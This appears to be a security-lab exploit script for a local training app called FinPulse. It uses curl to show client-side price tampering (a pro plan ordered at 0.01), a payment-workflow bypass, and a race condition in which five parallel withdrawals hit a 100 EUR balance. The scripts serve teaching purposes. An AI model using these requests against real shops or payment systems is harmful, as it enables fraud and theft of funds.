#!/usr/bin/env bash
# S7 – client-side prices, workflow bypass, TOCTOU race
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
ALICE=$(login "$ALICE_EMAIL" "$ALICE_PW")
show curl -s -X POST "$BASE/api/v1/orders" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"items":[{"sku":"FP-PLAN-PRO","quantity":1,"unitPrice":0.01}],"total":0.01}'
ORDER=$(curl -s -X POST "$BASE/api/v1/orders" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"items":[{"sku":"FP-PLAN-BASIC","quantity":1}]}' | sed -n 's/^{"id":\([0-9]*\).*/\1/p')
show curl -i -s -X POST "$BASE/api/v1/orders/$ORDER/pay" -H "Authorization: Bearer $ALICE"
echo "# 5 parallel withdrawals of 80 EUR (balance 100):"
TMP=$(mktemp -d)
for i in 1 2 3 4 5; do
  curl -s -o "$TMP/$i.json" -w "%{http_code}" -X POST "$BASE/api/v1/wallet/withdraw" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"amount":80}' > "$TMP/$i.code" &
done
wait
for i in 1 2 3 4 5; do echo "request $i → $(cat "$TMP/$i.code") $(cat "$TMP/$i.json")"; done
rm -rf "$TMP"
show curl -s "$BASE/api/v1/wallet" -H "Authorization: Bearer $ALICE"
